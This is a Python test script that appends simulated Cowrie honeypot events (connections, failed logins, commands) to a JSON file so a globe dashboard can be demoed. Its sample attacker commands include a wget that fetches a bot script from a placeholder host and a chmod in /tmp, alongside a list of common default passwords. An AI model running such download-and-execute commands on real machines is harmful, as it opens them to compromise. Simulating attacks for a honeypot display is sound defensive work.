"""Local test: writes fake Cowrie events so you can see the globe working before deploying.

Usage (from the honeypot-map folder):
    python fake_attacks.py            # keeps appending to demo.json
    # in another terminal:
    cd api && set COWRIE_LOG=..\\demo.json && uvicorn app:app --port 8000
"""
import json
import random
import time
from datetime import datetime, timezone

# Real public IPs (big cloud/ISP ranges) so geolocation returns something.
IPS = ["1.1.1.1", "8.8.8.8", "185.220.101.1", "45.33.32.156", "103.21.244.0", "177.54.144.1",
       "41.203.64.1", "200.160.2.3", "61.177.172.1", "92.63.197.1", "5.188.10.1", "218.92.0.1"]
USERS = ["root", "admin", "ubuntu", "test", "oracle", "pi", "user"]
PWS = ["123456", "password", "admin", "root", "12345678", "qwerty", "raspberry", "P@ssw0rd"]
CMDS = ["uname -a", "cat /proc/cpuinfo", "wget http://x.x/bot.sh", "cd /tmp; chmod +x a", "nproc"]

with open("demo.json", "a", encoding="utf-8") as f:
    while True:
        ip = random.choice(IPS)
        now = datetime.now(timezone.utc).isoformat()
        evs = [{"eventid": "cowrie.session.connect", "src_ip": ip, "timestamp": now}]
        for _ in range(random.randint(1, 4)):
            evs.append({"eventid": "cowrie.login.failed", "src_ip": ip, "timestamp": now,
                        "username": random.choice(USERS), "password": random.choice(PWS)})
        if random.random() < 0.3:
            evs.append({"eventid": "cowrie.command.input", "src_ip": ip, "timestamp": now,
                        "input": random.choice(CMDS)})
        for e in evs:
            f.write(json.dumps(e) + "\n")
        f.flush()
        time.sleep(random.uniform(0.5, 2))
